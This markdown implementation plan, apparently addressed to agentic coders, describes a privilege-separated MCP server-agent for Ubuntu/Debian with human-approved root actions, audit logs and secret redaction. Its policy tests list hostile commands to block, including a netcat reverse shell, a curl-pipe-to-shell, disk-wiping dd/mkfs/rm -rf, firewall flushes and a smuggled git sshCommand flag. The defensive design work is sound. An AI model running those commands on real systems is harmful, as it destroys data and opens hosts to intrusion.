# Ethical Ubuntu/Debian Server-Agent Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Build a zero-dependency Python 3.10+ MCP Server-Agent for Ubuntu/Debian servers with architectural privilege separation (direct non-root file/command execution, mandatory human CLI approval for root actions/files), ethical Tier 0 guardrails, tamper-evident SHA-256 hash-chained audit logs, and a consent-first one-line installer that outputs configs for Antigravity, Codex CLI, OpenCode, and other MCP clients.

**Architecture:** The agent runs exclusively as an unprivileged `server-agent` Linux user (no `sudo`) reachable over key-only SSH ForcedCommand (`stdio` MCP JSON-RPC 2.0). Safe non-root file and allowlisted command operations execute directly via `FileOps` and `NonRootExecutor` (`shell=False`, `realpath` jailed); privileged commands and root file edits are validated against a root-owned `policy.json`, queued into SQLite with SHA-256 anti-TOCTOU fingerprints, and only executed when a human admin inspects and confirms them via `sudo server-agent-approve`.

**Tech Stack:** Python 3.10+ standard library (`json`, `sqlite3`, `subprocess`, `hashlib`, `difflib`, `pathlib`, `urllib.request`, `unittest`), POSIX Bash (`scripts/install.sh`, `scripts/bootstrap.sh`, `scripts/uninstall.sh`).

**Spec:** `docs/superpowers/specs/2026-12-11-ethical-server-agent-design.md`

## Global Constraints

- **Target Server OS:** Ubuntu 20.04+ / Debian 11+ (must also pass all unit tests cleanly on Windows and Linux).
- **Runtime Dependencies:** Python 3.10+ standard library only — zero third-party packages.
- **Privilege Separation:** Agent user `server-agent` must NEVER have `sudo` membership or `/etc/sudoers` entries; `/opt/ethical-server-agent` and `/etc/ethical-server-agent/policy.json` are owned by `root:server-agent` and read-only to the agent.
- **No Shell Execution:** Every subprocess call MUST use explicit `argv: list[str]` with `shell=False` and sanitized `env`.
- **Anti-TOCTOU Approval:** Admin CLI must load request and staged bytes into memory once, verify SHA-256 staged hash + request fingerprint + expiry + re-run `PolicyEngine` as root, display exact command/diff, require typed confirmation, and execute only verified in-memory data.
- **Ethical Consent Gate:** `install.sh` / `bootstrap.sh` must display planned changes, support `--dry-run`, and require explicit `/dev/tty` confirmation (`YES`) unless `--accept-ethical-policy` is passed explicitly.
- **Stdio Purity:** `server-agent-mcp` must write ONLY JSON-RPC 2.0 messages to `stdout`; all diagnostics go to `stderr` or audit logs.

---

## File Structure

| File | Responsibility |
| :--- | :--- |
| `ethical_server_agent/__init__.py` | Package version and public metadata |
| `ethical_server_agent/config.py` | Runtime path resolution, policy dataclasses, JSON loader & validator |
| `ethical_server_agent/redactor.py` | Secret redaction for strings and nested JSON structures |
| `ethical_server_agent/policy.py` | Tier 0 hard-denylist, realpath jail, Tier 1 non-root & Tier 2 root policy checks |
| `ethical_server_agent/audit.py` | SHA-256 hash-chained JSONL audit logger, tail reader, and chain verifier |
| `ethical_server_agent/approvals.py` | SQLite approval queue, SHA-256 fingerprints, TTL expiration, staged file store |
| `ethical_server_agent/notifier.py` | Optional HTTPS-only read-only webhook alert sender |
| `ethical_server_agent/file_ops.py` | Realpath-jailed list/search/read/write/edit, unified diff, atomic root backup & write |
| `ethical_server_agent/executor.py` | Safe non-root subprocess executor (`shell=False`, env scrub, timeout, caps) & `server_health` |
| `ethical_server_agent/mcp_server.py` | Transport-agnostic `MCPDispatcher` (12 tools) + newline-delimited `StdioMCPServer` |
| `ethical_server_agent/approver_cli.py` | Admin CLI (`list`, `inspect`, `approve`, `reject`, `verify-audit`) |
| `bin/server-agent-mcp` | Thin executable entrypoint for SSH ForcedCommand |
| `bin/server-agent-approve` | Thin executable entrypoint for admin CLI |
| `config/policy.ubuntu-debian.example.json` | Default Ubuntu/Debian policy template |
| `config/client-templates/*` | Ready-to-use snippets for Antigravity, Codex CLI, OpenCode, Claude Desktop, SSH & Tunnels |
| `scripts/install.sh` | Consent-first Ubuntu/Debian installer with self-check and multi-client config printer |
| `scripts/bootstrap.sh` | One-line remote wrapper that fetches repo and invokes `install.sh` via `/dev/tty` |
| `scripts/uninstall.sh` | Interactive uninstaller preserving audit logs/backups by default |
| `README.md` | Clear quickstart, security model, one-line install, and client guides |
| `tests/test_*.py` | Cross-platform `unittest` suite covering every module and end-to-end stdio smoke test |

---

### Task 1: Config Loader, Default Ubuntu/Debian Policy, & Secret Redactor

**Files:**
- Create: `ethical_server_agent/__init__.py`
- Create: `ethical_server_agent/config.py`
- Create: `ethical_server_agent/redactor.py`
- Create: `config/policy.ubuntu-debian.example.json`
- Test: `tests/test_config_and_redactor.py`

**Interfaces:**
- Consumes: Python stdlib (`dataclasses`, `json`, `os`, `pathlib`, `re`).
- Produces:
  - `RuntimePaths(policy_path: Path, state_dir: Path, log_dir: Path, backup_dir: Path)` with `RuntimePaths.from_env() -> RuntimePaths`
  - `CommandRule(executable: str, allowed_subcommands: tuple[str, ...] = (), denied_flags: tuple[str, ...] = (), max_args: int = 32)`
  - `PolicyConfig` frozen dataclass with `allowed_read_paths`, `allowed_write_paths`, `allowed_root_write_paths`, `nonroot_allowlist`, `root_allowlist`, `default_cwd`, `nonroot_timeout_seconds`, `root_timeout_seconds`, `approval_ttl_seconds`, `max_read_bytes`, `max_write_bytes`, `max_output_bytes`, `redact_secrets`, `webhook_url`
  - `load_policy(path: Path) -> PolicyConfig`
  - `redact_text(text: str) -> str`
  - `redact_obj(obj: Any) -> Any`

- [ ] **Step 1: Write the failing tests**

Create `tests/test_config_and_redactor.py`:
```python
import json
import tempfile
import unittest
from pathlib import Path

from ethical_server_agent.config import PolicyConfig, RuntimePaths, load_policy
from ethical_server_agent.redactor import redact_obj, redact_text


class TestConfigAndRedactor(unittest.TestCase):
    def test_load_example_ubuntu_debian_policy(self):
        example = Path(__file__).resolve().parents[1] / "config" / "policy.ubuntu-debian.example.json"
        policy = load_policy(example)
        self.assertIsInstance(policy, PolicyConfig)
        self.assertIn("/srv/projects", policy.allowed_write_paths)
        self.assertIn("git", policy.nonroot_allowlist)
        self.assertIn("systemctl", policy.root_allowlist)
        self.assertEqual(policy.approval_ttl_seconds, 600)

    def test_load_policy_rejects_non_https_webhook(self):
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / "policy.json"
            p.write_text(
                json.dumps({
                    "allowed_read_paths": [tmp],
                    "allowed_write_paths": [tmp],
                    "allowed_root_write_paths": [],
                    "nonroot_allowlist": {},
                    "root_allowlist": {},
                    "notifications": {"webhook_url": "http://insecure.example/hook"},
                }),
                encoding="utf-8",
            )
            with self.assertRaises(ValueError):
                load_policy(p)

    def test_redact_text_masks_keys_tokens_and_passwords(self):
        sample = (
            "Authorization: Bearer supersecret.jwt.token\n"
            "AWS=AKIA1234567890ABCDEF\n"
            "GH=ghp_1234567890abcdefghij1234567890abcd\n"
            "OPENAI=sk-proj-abcdefghijklmnopqrstuvwxyz123456\n"
            "DB_PASSWORD=my_secret_pw\n"
            "-----BEGIN OPENSSH PRIVATE KEY-----\nabcdef123456\n-----END OPENSSH PRIVATE KEY-----\n"
        )
        redacted = redact_text(sample)
        self.assertNotIn("supersecret.jwt.token", redacted)
        self.assertNotIn("AKIA1234567890ABCDEF", redacted)
        self.assertNotIn("ghp_1234567890abcdefghij1234567890abcd", redacted)
        self.assertNotIn("sk-proj-abcdefghijklmnopqrstuvwxyz123456", redacted)
        self.assertNotIn("my_secret_pw", redacted)
        self.assertNotIn("abcdef123456", redacted)
        self.assertIn("[REDACTED", redacted)

    def test_redact_obj_handles_nested_structures(self):
        data = {"headers": ["Authorization: Bearer abcdef12345"], "nested": {"token": "API_TOKEN=xyz987654"}}
        cleaned = redact_obj(data)
        self.assertNotIn("abcdef12345", cleaned["headers"][0])
        self.assertNotIn("xyz987654", cleaned["nested"]["token"])

    def test_runtime_paths_from_env(self):
        paths = RuntimePaths.from_env({
            "ESA_POLICY_PATH": "/tmp/p.json",
            "ESA_STATE_DIR": "/tmp/state",
            "ESA_LOG_DIR": "/tmp/logs",
            "ESA_BACKUP_DIR": "/tmp/backups",
        })
        self.assertEqual(paths.policy_path, Path("/tmp/p.json"))
        self.assertEqual(paths.state_dir, Path("/tmp/state"))
        self.assertEqual(paths.log_dir, Path("/tmp/logs"))
        self.assertEqual(paths.backup_dir, Path("/tmp/backups"))


if __name__ == "__main__":
    unittest.main()
```

- [ ] **Step 2: Run test to verify it fails**

Run: `python -m unittest tests/test_config_and_redactor.py -v`
Expected: FAIL (`ModuleNotFoundError: No module named 'ethical_server_agent'`).

- [ ] **Step 3: Implement `__init__.py`, `config.py`, `redactor.py`, and `config/policy.ubuntu-debian.example.json`**

Write `ethical_server_agent/__init__.py` (`__version__ = "0.1.0"`), `ethical_server_agent/config.py` with full dataclass validation (`RuntimePaths`, `CommandRule`, `PolicyConfig`, `load_policy`), `ethical_server_agent/redactor.py` with compiled regex patterns for PEM/OpenSSH private keys, AWS keys, GitHub tokens (`ghp_`/`github_pat_`), OpenAI/Anthropic `sk-` keys, Bearer tokens, and `PASSWORD`/`SECRET`/`TOKEN`/`API_KEY` assignments, plus `config/policy.ubuntu-debian.example.json` matching Section 4 of the spec.

- [ ] **Step 4: Run test to verify it passes**

Run: `python -m unittest tests/test_config_and_redactor.py -v`
Expected: PASS (5 tests OK).

---

### Task 2: Three-Tier Ethical Policy Engine

**Files:**
- Create: `ethical_server_agent/policy.py`
- Test: `tests/test_policy.py`

**Interfaces:**
- Consumes: `PolicyConfig`, `CommandRule` from `ethical_server_agent.config`.
- Produces:
  - `PolicyDecision(allowed: bool, tier: str, reason: str)`
  - `PolicyEngine(policy: PolicyConfig)`
    - `check_read_path(path: str | Path) -> PolicyDecision`
    - `check_write_path(path: str | Path) -> PolicyDecision`
    - `check_root_write_path(path: str | Path) -> PolicyDecision`
    - `check_nonroot_command(argv: list[str], cwd: str | None) -> PolicyDecision`
    - `check_root_command(argv: list[str], cwd: str | None) -> PolicyDecision`
    - `summary() -> dict[str, Any]`

- [ ] **Step 1: Write the failing tests**

Create `tests/test_policy.py` covering:
- Tier 0 hard-denylist blocks `/etc/shadow`, `/etc/sudoers`, `~/.ssh/id_rsa`, `~/.ssh/authorized_keys`, `/etc/ethical-server-agent/policy.json`, `/opt/ethical-server-agent/bin/server-agent-mcp` even if someone misconfigures `policy.json` to include `/etc` or `/opt`.
- Tier 0 blocks `rm -rf /`, `mkfs.ext4 /dev/sda1`, `dd if=/dev/zero of=/dev/sda`, `sudo ls`, `bash -c "id"`, `nc -e /bin/sh 1.2.3.4 4444`, `ufw disable`, `iptables -F`, `curl http://x | sh` in BOTH `check_nonroot_command` and `check_root_command`.
- Path traversal (`../etc/passwd`) and symlink escape (a symlink inside workspace pointing outside workspace) are rejected for both read and write.
- Tier 1 allows configured non-root commands (`git status`, `systemctl status nginx`) with `cwd` inside allowed paths, rejects unlisted executables, rejects denied flags (`find . -exec rm {} ;`, `git -c core.sshCommand=evil status`), and rejects executable names containing `/` or `\\`.
- Tier 2 allows configured root commands (`systemctl restart nginx`, `apt-get update`, `ufw allow 443/tcp`) and rejects `apt-get --allow-unauthenticated install foo` or `chown` outside allowed write paths.
- `check_root_write_path` allows `/etc/nginx/sites-available/app.conf` and denies `/etc/sudoers.d/agent`.

- [ ] **Step 2: Run test to verify it fails**

Run: `python -m unittest tests/test_policy.py -v`
Expected: FAIL (`ModuleNotFoundError: No module named 'ethical_server_agent.policy'`).

- [ ] **Step 3: Implement `ethical_server_agent/policy.py`**

Implement `PolicyDecision` and `PolicyEngine` enforcing:
- Normalized POSIX-style and OS-native path resolution (`os.path.realpath` for existing targets, parent `realpath` + leaf name for non-existing write targets, rejecting any symlink component escaping the root).
- Hard-coded Tier 0 protected path segments & prefixes checked before any allowlist.
- Hard-coded Tier 0 denied executables & dangerous argument patterns checked before Tier 1 and Tier 2.
- Strict `argv` validation (non-empty list of strings, no NUL bytes, no slashes in `argv[0]`, `max_args`, `allowed_subcommands`, `denied_flags`, and `chown`/`chmod` target validation).

- [ ] **Step 4: Run test to verify it passes**

Run: `python -m unittest tests/test_policy.py -v`
Expected: PASS.

---

### Task 3: Tamper-Evident Hash-Chained Audit Logger

**Files:**
- Create: `ethical_server_agent/audit.py`
- Test: `tests/test_audit.py`

**Interfaces:**
- Consumes: `redact_obj`, `redact_text` from `ethical_server_agent.redactor`.
- Produces:
  - `GENESIS_HASH = "0" * 64`
  - `AuditLogger(log_path: Path, actor: str, redact: bool = True)`
    - `record(action: str, decision: str, target: str, details: dict[str, Any] | None = None) -> dict[str, Any]`
    - `tail(limit: int = 20) -> list[dict[str, Any]]`
  - `verify_audit_log(log_path: Path) -> tuple[bool, str, int]`

- [ ] **Step 1: Write the failing tests**

Create `tests/test_audit.py` testing:
- Appending multiple entries increments `seq` from 1, links `prev_hash` to prior `entry_hash`, and starts from `GENESIS_HASH`.
- Secret values in `target` and `details` are automatically redacted before hashing/writing.
- `verify_audit_log` returns `(True, "OK", count)` on a valid chain (and `(True, "EMPTY", 0)` on an empty/missing log).
- Modifying any field in line 2, deleting line 1, or inserting a forged line causes `verify_audit_log` to return `(False, <descriptive error>, <line_no>)`.
- `tail(limit)` returns the last `limit` parsed entries safely.

- [ ] **Step 2: Run test to verify it fails**

Run: `python -m unittest tests/test_audit.py -v`
Expected: FAIL (`ModuleNotFoundError: No module named 'ethical_server_agent.audit'`).

- [ ] **Step 3: Implement `ethical_server_agent/audit.py`**

Implement `AuditLogger` using canonical JSON (`sort_keys=True, separators=(",", ":")`) for SHA-256 hashing, recovering last `seq` and `entry_hash` on open, and file locking (`fcntl.flock` when available on Linux) to prevent concurrent corruption. Implement `verify_audit_log` and `read_audit_tail`.

- [ ] **Step 4: Run test to verify it passes**

Run: `python -m unittest tests/test_audit.py -v`
Expected: PASS.

---

### Task 4: SQLite Approval Queue, Anti-TOCTOU Fingerprints, & Webhook Notifier

**Files:**
- Create: `ethical_server_agent/approvals.py`
- Create: `ethical_server_agent/notifier.py`
- Test: `tests/test_approvals.py`

**Interfaces:**
- Consumes: `redact_text` from `ethical_server_agent.redactor`.
- Produces:
  - `ApprovalIntegrityError(Exception)`
  - `ApprovalStateError(Exception)`
  - `ApprovalRecord` dataclass (`request_id`, `kind`, `status`, `argv`, `cwd`, `target_path`, `staged_path`, `staged_sha256`, `diff_preview`, `reason`, `rollback_note`, `fingerprint`, `created_at`, `expires_at`, `decided_by`, `decided_at`, `decision_note`, `exit_code`, `stdout`, `stderr`, `completed_at`)
  - `compute_fingerprint(...) -> str`
  - `ApprovalQueue(state_dir: Path)`
    - `create_command_request(argv: list[str], cwd: str | None, reason: str, rollback_note: str | None, ttl_seconds: int) -> ApprovalRecord`
    - `create_file_write_request(target_path: str, content_bytes: bytes, diff_preview: str, reason: str, rollback_note: str | None, ttl_seconds: int) -> ApprovalRecord`
    - `get_request(request_id: str) -> ApprovalRecord | None`
    - `list_requests(status: str | None = None, limit: int = 50) -> list[ApprovalRecord]`
    - `load_and_verify_for_approval(request_id: str, expected_fingerprint_prefix: str | None = None) -> tuple[ApprovalRecord, bytes | None]`
    - `mark_executing(request_id: str, admin_user: str) -> None`
    - `mark_completed(request_id: str, exit_code: int, stdout: str, stderr: str, failed: bool = False) -> None`
    - `reject_request(request_id: str, admin_user: str, note: str = "") -> ApprovalRecord`
  - `send_webhook_notification(webhook_url: str | None, record: ApprovalRecord, urlopen_fn=None) -> bool`

- [ ] **Step 1: Write the failing tests**

Create `tests/test_approvals.py` testing:
- Creating a `root_command` request stores `PENDING` status, deterministic SHA-256 fingerprint, and valid expiry timestamp.
- Creating a `root_file_write` request writes staged bytes to `staged/<id>.payload` with matching `staged_sha256` and returns verified bytes on `load_and_verify_for_approval`.
- **Anti-TOCTOU test 1:** Tampering with `argv` directly in SQLite after queueing causes `load_and_verify_for_approval` to raise `ApprovalIntegrityError`.
- **Anti-TOCTOU test 2:** Tampering with `staged/<id>.payload` on disk after queueing causes `load_and_verify_for_approval` to raise `ApprovalIntegrityError`.
- **Anti-TOCTOU test 3:** Passing a wrong `--fingerprint` prefix raises `ApprovalIntegrityError`.
- **TTL Expiry test:** A request with past `expires_at` transitions automatically to `EXPIRED` and raises `ApprovalStateError` on `load_and_verify_for_approval`.
- Lifecycle transitions: `PENDING` → `APPROVED_EXECUTING` → `COMPLETED` (with redacted stdout/stderr) and `PENDING` → `REJECTED`.
- `send_webhook_notification` rejects non-HTTPS URLs, posts only non-secret fields (no staged file content) on HTTPS URLs, and returns `False` without raising on network errors.

- [ ] **Step 2: Run test to verify it fails**

Run: `python -m unittest tests/test_approvals.py -v`
Expected: FAIL (`ModuleNotFoundError`).

- [ ] **Step 3: Implement `ethical_server_agent/approvals.py` and `ethical_server_agent/notifier.py`**

Implement `ApprovalQueue` with SQLite WAL mode, schema migration/creation, atomic transitions (`WHERE status = 'PENDING'`), `load_and_verify_for_approval` reading DB row and staged bytes into memory once and recomputing both hashes, and helper `preserve_state_ownership` (no-op on Windows or non-root; restores `db` parent directory uid/gid on Linux when run by root). Implement `send_webhook_notification` in `notifier.py`.

- [ ] **Step 4: Run test to verify it passes**

Run: `python -m unittest tests/test_approvals.py -v`
Expected: PASS.

---

### Task 5: Safe File Operations & Non-Root Command Executor

**Files:**
- Create: `ethical_server_agent/file_ops.py`
- Create: `ethical_server_agent/executor.py`
- Test: `tests/test_file_ops.py`
- Test: `tests/test_executor.py`

**Interfaces:**
- Consumes: `PolicyEngine` from `ethical_server_agent.policy`, `redact_text` from `ethical_server_agent.redactor`.
- Produces:
  - `FileOperationError(PermissionError)` / `FileValidationError(ValueError)`
  - `FileOps(policy_engine: PolicyEngine)`
    - `list_directory(path: str, max_entries: int = 200) -> dict[str, Any]`
    - `search_files(root_path: str, query: str, glob_pattern: str | None = None, regex: bool = False, max_results: int = 100) -> dict[str, Any]`
    - `read_file(path: str, start_line: int = 1, end_line: int | None = None) -> dict[str, Any]`
    - `write_file(path: str, content: str, create_dirs: bool = False) -> dict[str, Any]`
    - `edit_file(path: str, target: str, replacement: str, expected_occurrences: int = 1) -> dict[str, Any]`
    - `build_unified_diff(target_path: str, new_text: str) -> tuple[str, bool]`
    - `atomic_root_write_with_backup(target_path: Path, content_bytes: bytes, backup_dir: Path) -> Path | None`
  - `NonRootExecutor(policy_engine: PolicyEngine)`
    - `server_health() -> dict[str, Any]`
    - `run_command(argv: list[str], cwd: str | None = None, timeout_seconds: int | None = None) -> dict[str, Any]`

- [ ] **Step 1: Write the failing tests**

Create `tests/test_file_ops.py` testing:
- `write_file`, `read_file` (with line ranges and secret redaction), `edit_file` (exact match succeeds, mismatched occurrence count fails without modifying file), `list_directory`, and `search_files` (plain & regex, skips sensitive files).
- Refusal of writes exceeding `max_write_bytes`, writes outside `allowed_write_paths`, and symlink escapes.
- `build_unified_diff` generates unified diff for existing files and marks new files cleanly.
- `atomic_root_write_with_backup` backs up existing target into `backup_dir` before atomically replacing target.

Create `tests/test_executor.py` testing:
- `run_command` executes an allowlisted command (`python` / `python3` or `uname` cross-platform test command) with `shell=False`, sanitized environment (custom `SECRET_ENV` not leaked unless allowed), and returns `exit_code`, `stdout`, `stderr`, `truncated`.
- `run_command` denies unallowlisted commands and Tier 0 commands without spawning a process.
- `run_command` enforces timeout cleanly and truncates oversized output + redacts secrets in output.
- `server_health` returns OS, hostname, uptime/disk metrics dictionary cleanly on both Windows and Linux.

- [ ] **Step 2: Run tests to verify they fail**

Run: `python -m unittest tests/test_file_ops.py tests/test_executor.py -v`
Expected: FAIL (`ModuleNotFoundError`).

- [ ] **Step 3: Implement `ethical_server_agent/file_ops.py` and `ethical_server_agent/executor.py`**

Implement `FileOps` (atomic writes using `tempfile.NamedTemporaryFile(dir=parent, delete=False)` + `flush` + `os.fsync` + `os.replace`, cleaning up temp file on error) and `NonRootExecutor` (`subprocess.run(argv, shell=False, cwd=resolved_cwd, env=safe_env, capture_output=True, timeout=timeout)` with byte-cap truncation and secret redaction).

- [ ] **Step 4: Run tests to verify they pass**

Run: `python -m unittest tests/test_file_ops.py tests/test_executor.py -v`
Expected: PASS.

---

### Task 6: Transport-Agnostic MCP Server, Admin CLI Approver, & Launchers

**Files:**
- Create: `ethical_server_agent/mcp_server.py`
- Create: `ethical_server_agent/approver_cli.py`
- Create: `bin/server-agent-mcp`
- Create: `bin/server-agent-approve`
- Test: `tests/test_mcp_server.py`
- Test: `tests/test_approver_cli.py`

**Interfaces:**
- Consumes: `RuntimePaths`, `load_policy`, `PolicyEngine`, `AuditLogger`, `verify_audit_log`, `ApprovalQueue`, `send_webhook_notification`, `FileOps`, `NonRootExecutor`.
- Produces:
  - `MCPDispatcher` with `handle_message(message: dict[str, Any]) -> dict[str, Any] | None`
  - `StdioMCPServer(dispatcher: MCPDispatcher, stdin=None, stdout=None)` with `serve_forever() -> int`
  - `approver_cli.main(argv: list[str] | None = None, ...) -> int` supporting `list`, `inspect`, `approve`, `reject`, `verify-audit`
  - Executable entrypoints `bin/server-agent-mcp` and `bin/server-agent-approve`

- [ ] **Step 1: Write the failing tests**

Create `tests/test_mcp_server.py` testing:
- `initialize` negotiates protocol version (`2024-11-05` or `2025-03-26`) and returns `capabilities.tools`.
- `notifications/initialized` returns `None` (no JSON-RPC reply).
- `ping` returns `{}`.
- `tools/list` returns all 12 tools (`server_health`, `list_directory`, `search_files`, `read_file`, `write_file`, `edit_file`, `run_nonroot_command`, `request_root_command`, `request_root_file_write`, `get_approval_status`, `get_policy_summary`, `get_audit_tail`).
- `tools/call` for `write_file`, `edit_file`, `read_file`, `list_directory`, `search_files` succeeds directly in allowed workspace and logs entries to `agent-audit.jsonl`.
- `tools/call` for `request_root_command` queues a `PENDING` request for allowlisted root command, and rejects Tier 0 commands (`rm -rf /`, `sudo su`) with `isError: true` WITHOUT creating a queue entry.
- `tools/call` for `request_root_file_write` stages content and creates a `PENDING` request, while rejecting `/etc/sudoers`.
- `tools/call` for `get_policy_summary` and `get_audit_tail` returns expected structured output.
- Malformed JSON-RPC input returns standard `-32700` / `-32601` / `-32602` JSON-RPC error objects.

Create `tests/test_approver_cli.py` testing:
- `list` shows pending requests.
- `inspect <id>` prints command/diff and fingerprint.
- `approve <id>` prompts for `APPROVE <short-id>`, rejects wrong confirmation text without executing, executes via injected runner on exact confirmation, marks `COMPLETED`, and records an entry in `admin-audit.jsonl`.
- `approve <id>` for `root_file_write` backs up existing target file, atomically writes verified staged bytes, marks `COMPLETED`, and logs to `admin-audit.jsonl`.
- `approve <id>` aborts cleanly if DB row or staged file was tampered with (integrity failure).
- `reject <id> --note "not needed"` marks `REJECTED` and logs to `admin-audit.jsonl`.
- `verify-audit` returns exit code 0 on valid logs and exit code 1 when either log is tampered.

- [ ] **Step 2: Run tests to verify they fail**

Run: `python -m unittest tests/test_mcp_server.py tests/test_approver_cli.py -v`
Expected: FAIL (`ModuleNotFoundError`).

- [ ] **Step 3: Implement `mcp_server.py`, `approver_cli.py`, `bin/server-agent-mcp`, and `bin/server-agent-approve`**

Implement `MCPDispatcher` & `StdioMCPServer` cleanly (strict stdout JSON-RPC only, full audit logging on every call). Implement `approver_cli.py` with re-validation against `PolicyEngine`, typed confirmation, atomic backup+write for root files, optional `--fingerprint` prefix check, and `verify-audit`. Create thin Python launcher scripts `bin/server-agent-mcp` and `bin/server-agent-approve` that add the project root to `sys.path` and invoke `main()`.

- [ ] **Step 4: Run tests to verify they pass**

Run: `python -m unittest tests/test_mcp_server.py tests/test_approver_cli.py -v`
Expected: PASS.

---

### Task 7: Consent-First One-Line Ubuntu/Debian Installer, Uninstaller, Client Templates, README, & E2E Tests

**Files:**
- Create: `scripts/install.sh`
- Create: `scripts/bootstrap.sh`
- Create: `scripts/uninstall.sh`
- Create: `config/client-templates/antigravity-mcp.json`
- Create: `config/client-templates/codex-config.toml`
- Create: `config/client-templates/opencode.json`
- Create: `config/client-templates/claude-desktop-mcp.json`
- Create: `config/client-templates/ssh-and-tunnels.md`
- Create: `README.md`
- Test: `tests/test_scripts_and_e2e.py`

**Interfaces:**
- Consumes: `bin/server-agent-mcp`, `bin/server-agent-approve`, `config/policy.ubuntu-debian.example.json`.
- Produces: Complete deployable Ubuntu/Debian installation package + client templates + full end-to-end stdio smoke test.

- [ ] **Step 1: Write the failing tests**

Create `tests/test_scripts_and_e2e.py` testing:
- All JSON client templates parse as valid JSON and reference the SSH MCP transport.
- `scripts/install.sh` contains Ubuntu/Debian OS verification, `--dry-run`, `/dev/tty` consent check, ForcedCommand `no-pty,no-port-forwarding,no-X11-forwarding,no-agent-forwarding`, NO `NOPASSWD` sudoers grants for `server-agent`, and post-install self-check.
- `scripts/bootstrap.sh` does not silently execute without passing through the consent gate in `install.sh`.
- Full **End-to-End Stdio Subprocess Smoke Test**: spawns `python bin/server-agent-mcp` in a real subprocess with temp `ESA_*` env vars, sends JSON-RPC `initialize` → `notifications/initialized` → `tools/list` → `write_file` → `read_file` → `request_root_file_write`, closes stdin cleanly, then runs `approver_cli` to approve the root file write, then queries `get_approval_status` via a second MCP call to verify `COMPLETED` and checks `verify-audit` passes on both logs!

- [ ] **Step 2: Run test to verify it fails**

Run: `python -m unittest tests/test_scripts_and_e2e.py -v`
Expected: FAIL (missing scripts/templates).

- [ ] **Step 3: Create `scripts/install.sh`, `scripts/bootstrap.sh`, `scripts/uninstall.sh`, client templates, and `README.md`**

Ensure:
- All `.sh` scripts use LF line endings, `set -euo pipefail`, clear Indonesian/English operator prompts, and strict permission setup matching Section 2 of the spec.
- `install.sh` prints ready-to-paste configs for Antigravity, Codex CLI, OpenCode, Claude Desktop, and SSH/Tailscale/Cloudflare Tunnel at the end of installation.
- `README.md` clearly explains the ethical principles, one-line Ubuntu/Debian installation, laptop-without-public-IP SSH & tunnel setup, daily workflow (non-root auto vs root approval), and security verification.

- [ ] **Step 4: Run full test suite & shell syntax check**

Run: `python -m unittest discover -s tests -v`
Expected: ALL tests PASS with 0 errors and 0 failures.
If `bash` is available in PATH, also run `bash -n scripts/install.sh scripts/bootstrap.sh scripts/uninstall.sh`.

---

## Self-Review Checklist (Verified Against Spec)
- Section 1 (Ethical Principles & Privilege Separation): Covered by Tasks 2, 4, 6, 7.
- Section 2 (Architecture & Ubuntu/Debian Ownership Table): Covered by Tasks 1, 6, 7 (`install.sh` exact chmod/chown).
- Section 3 (MCP JSON-RPC 2.0 & 12 Tools + Transport-Agnostic Dispatcher): Covered by Tasks 5, 6.
- Section 4 (Three-Tier Policy Engine & Tier 0 Hard-Denylist): Covered by Tasks 1, 2.
- Section 5 (Anti-TOCTOU Fingerprint, Dual Hash-Chain Audit, Webhook, Redactor): Covered by Tasks 1, 3, 4, 6.
- Section 6 (One-Line Consent-First Installer + Multi-Client Configs + Uninstall): Covered by Task 7.
- Section 7 (Repository Structure & Cross-Platform Verification): Covered across Tasks 1–7.
